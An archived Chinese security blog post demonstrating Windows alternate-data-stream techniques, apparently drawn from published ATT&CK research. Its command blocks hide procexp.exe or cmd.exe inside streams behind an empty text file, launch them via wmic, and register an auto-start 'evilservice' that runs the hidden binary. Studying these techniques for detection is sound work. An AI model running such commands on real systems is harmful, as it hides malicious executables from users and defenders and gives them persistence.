---
title: ADS2 数据流
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/ADS2.html
published_at: '2018-04-12'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- windows
- ATT&CK
summary: 视频演示： 1234echo "empty file" > c:\ADS\file.txtmakecab c:\ADS\procexp.exe c:\ADS\procexp.cabextrac32 C:\ADS\procexp.cab
  c:\ADS\file.txt:procexp.exewmic process ca...
license: 版权归原作者所有
content_hash: sha256:7836f9ceef2ee3f6d1f67994b3bb44ad66d2164040579708f92896645bfcfdc2
---

> **原文标题**：ADS2 数据流
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/ADS2.html>
> **发布日期**：2018-04-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 视频演示：

```powershell
echo "empty file" > c:\ADS\file.txt
makecab c:\ADS\procexp.exe c:\ADS\procexp.cab
extrac32 C:\ADS\procexp.cab c:\ADS\file.txt:procexp.exe
wmic process call create '"c:\ADS\file.txt:procexp.exe"'
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/86746AC5B99E0AF97FED1A7D5C35B43E.jpg)

```stylus
echo "empty file" > c:\ADS\file.txt
findstr /V /L W3AllLov3DonaldTrump c:\ADS\procexp.exe > c:\ADS\file.txt:procexp.exe
wmic process call create '"c:\ADS\file.txt:procexp.exe"'
```

```stylus
echo "empty file" > c:\ADS\file.txt
type c:\windows\system32\cmd.exe > c:\ADS\file.txt:cmd.exe
sc create evilservice binPath= "\"c:\ADS\file.txt:cmd.exe\" /c echo works > \"c:\ADS\works.txt\"" DisplayName= "evilservice" start= auto
sc start evilservice
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/508B058DD7C2020EB3B2DB5B0FD6939C.jpg)

```stylus
print /d:c:\Users\demon\1.txt:procexp.exe c:\Users\demon\procexp.exe
wmic process call create '"C:\Users\demon\1.txt:procexp.exe"'
```

<https://www.youtube.com/watch?v=nPBcSP8M7KE&feature=youtu.be>

Link: <https://oddvar.moe/2018/04/11/putting-data-in-alternate-data-streams-and-how-to-execute-it-part-2/>
